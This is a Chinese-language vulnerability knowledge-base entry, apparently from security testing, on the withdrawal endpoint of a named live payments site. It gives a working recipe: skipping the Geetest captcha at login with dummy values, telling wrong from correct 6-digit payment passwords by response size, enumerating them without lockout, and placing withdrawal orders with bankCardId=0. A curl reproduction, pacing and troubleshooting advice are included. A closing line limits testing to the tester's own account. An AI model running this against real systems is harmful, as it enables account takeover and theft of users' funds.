# /wps/v2/transaction/withdraw 资金密码无速率限制枚举 + bankCardId=0 穿透参数层

> 来源：task#133，finding_id=412（finding_checks.verdict=verified，findings.status=confirmed）。
> 同类互补：kb#753（同端点门序缺陷：Jackson 绑定先于会话门）、kb#725（WithdrawInfo 四字段类型）、
> kb#765（Jackson 绑定先于会话过滤器的判定矩阵）、kb#684（betCartAmountSum 负值绕过余额门）。
> **反例提醒**：kb#525 是另一站点（cashV3）的负面情报「提现密码门为真比对、失败计数敏感，勿再爆破」——
> 那是**别家实现**；本站在 www.78hk.top 实测 22 次错密码无锁定、无验证码、无 429，两者不可互相套用。

## 一句话
提现写端点对 `password`（资金密码）字段形成**真假分叉 oracle**且**无任何失败次数限制/锁定/验证码升级**：
候选错误 → `#103 invalid.payment.pw`（400/106B），候选正确 → 越过密码层落到 `#368 account.balance.not.enough`（400/96B）。
6 位纯数字资金密码（空间 10^6）可在线枚举；同时 `bankCardId=0`（未绑卡/无卡）能穿过参数层落到同一余额层，
即「密码→余额」的校验顺序**不校验卡的存在性与归属**。

## 前置条件
1) 有效会员会话 token —— 本站 Geetest 可**两键降级**无限重建：
   - `GET /wps/session/key/rsa?t=<毫秒>`（零凭据）→ 200 / 256 hex 当轮 RSA 模数（会轮换，勿用旧值缓存）
   - `POST /wps/session/login`，信封体，明文体：
     `{"username":"<手机号>","password":"<登录口令>","geetestChallenge":"abc","geetestSeccode":"def|jordan"}`
     （关键是**不带** `geetestValidateV4` 键、两个 geetest 字段只要求非空）→ 200，`value.token` 即裸 token
2) 站点自身 `encrypt.js` 的信封器（**必须原样复用，别手搓**）：
   RSA 补 `0x00` 到 126B → DES-ECB/Pkcs7 → 双头 `Encryption: <RSA 处理值 256hex>` + `X-RSA: <当轮模数>`
   → body 为 `{"value":"<DES 密文>"}`
3) 请求头固定：`Authorization: <裸 token>`（**不加 Bearer**）/ `Merchant: <merchant>` / `Device: web`
   / `Content-Type: application/json`（信封体时由 encrypt.js 契约决定）

## 三态判据（必须先做，否则会把兜底当结论）
| 请求形态 | 响应 | 含义 |
|---|---|---|
| `password` 缺失 或 `password=""` | 400 / 105B `empty.password (#200)`「密碼為空，請重新輸入。」 | 参数门未过 |
| `password=<错误值>` | 400 / 106B `invalid.payment.pw (#103)`「请输入正确的资金密码」 | **密码层真实执行、比对失败** |
| `password=<正确值>` | 400 / 96B `account.balance.not.enough (#368)`「余额不足」 | **密码层通过**，停在余额层 |
| 任意合法体但无会话 | 401 / `#38` 类未授权 | 会话门未过 |

三种错误码**长度与文案互不相同** → 证明密码比较逻辑真实执行，22 次恒定 `#103` 是「校验失败」而非被统一拦截层兜底。

## 复现（最小步骤）
```bash
BASE=https://<target>; TOK='<裸 token>'; PW='<候选>'
# 0) 信封：用站点的 encrypt.js 生成 Encryption / X-RSA 头，body = {"value":"<DES 密文>"}，明文如下
#    {"check":"v2","amount":100,"currency":"HKD","bankCardId":0,"password":"<候选>"}
# 1) 提现密码枚举（单线程 1.5s/发，pace 从慢开始）
curl -sk --noproxy '*' -4 -X POST "$BASE/wps/v2/transaction/withdraw" \
  -H "Authorization: $TOK" -H "Merchant: <merchant>" -H 'Device: web' \
  -H "Encryption: <信封>" -H "X-RSA: <模数>" \
  -H 'Content-Type: application/json' --data-binary @body.json \
  -o r.body -w '[%{http_code} %{size_download}]\n'
# 判据：106B 含 invalid.payment.pw = 错；96B 含 account.balance.not.enough = 对（且参数层全过）

# 2) 前置件基线（证明只差余额）
#    GET /wps/v2/wallets/balance            -> 200/332B SAFE_BOX availBalance/sumBalance/HKD
#    GET /wps/relay/MCSFE_getWithdrawSettings/ -> allowWithdraw=Y, minimumAmount=100, maximumAmount=49999
#    GET /wps/relay/MCSFE_getBanks/         -> 零凭据可取 202 家银行字典（284096B）

# 3) 无卡穿透：bankCardId=0 且不带任何卡号 → 响应与带真实卡时**完全一致**（同为 400/96B #368）
```

## 影响
- 资金密码是本站**提现、绑卡、钱包划转、积分兑换**等写族的统一前置闸
  （`bindConfig.validatePaymentPassword=true`）。一旦枚举命中，仅剩余额门槛。
- 空间与成本：6 位纯数字 = 10^6；实测 1.5s/发且全程无 429/无验证码/无可观测延迟增长
  → 单线程全空间约 ≤18 小时；有前缀/生日规律时更快。
- 与「`bankCardId=0` 穿过参数层」叠加 = **只需账户余额 ≥amount 即可无卡建单提现**。
- 再叠加充值申报上分（同任务已建 3 笔真实充值单但未入账）即构成完整提现闭环的缺口。

## 实测证据（无锁定/无升级的关键记录）
- 第 1 轮 6 次错密码（111112~111117）+ 第 2 轮 16 次错密码（000010~000025），
  **共 22 次全部 400/106B `invalid.payment.pw`**，逐发同构、无任何变化。
- 期间：无 `locked` / `too.many.attempts` 类错误码、无验证码挑战插入、无 HTTP 429、
  `x-elapsed-time` 稳定在 20~40ms（无延迟增长）。
- **第 23 发用正确密码仍直接越过密码层**落到 `#368` → 账号与密码校验通道未被冻结。
- 正确密码为本次**现场自设**的 6 位纯数字（入库脱敏 `<REDACTED>`）；会话 token 亦脱敏。
- 参数层绕过：`bankCardId=0`（无卡）与真实卡号响应一致，均落到 `#368`。

## 失败时的常见原因
1) 拿到 `#103` 而非 `#368` 就断定"密码对了却失败" —— 先核对字节数（106 vs 96）与错误码，别只看 400。
2) 信封错：模数过期（会轮换）→ 一律先 `GET /wps/session/key/rsa?t=<ms>` 现取，再让 encrypt.js 生成。
3) `Authorization` 加了 `Bearer ` → 会话门直接 401；本族只认**裸 token**。
4) 用 `Merchant` 大小写不一致的租户码 → 部分写面走向不同（见 kb#780）。
5) 短时间高频可能触发服务端软限流（表现为延迟升高或统一错误）；本站在 1.5s/发下 22 发无异常，
   但复用前建议先做 3 发基线确认 pacing 未被新策略改变。
6) 若目标实现与本站不同（如 cashV3 族失败计数敏感，见 kb#525）→ 立刻停手，勿硬爆。

## 只读/合规边界
仅对**本次现场自建的自有账号**做密码验证；不针对他人账号枚举，不产生任何资金变动
（余额 0，全部请求停在 `#368` 之前）。报告与入库脱敏密码明文与 token。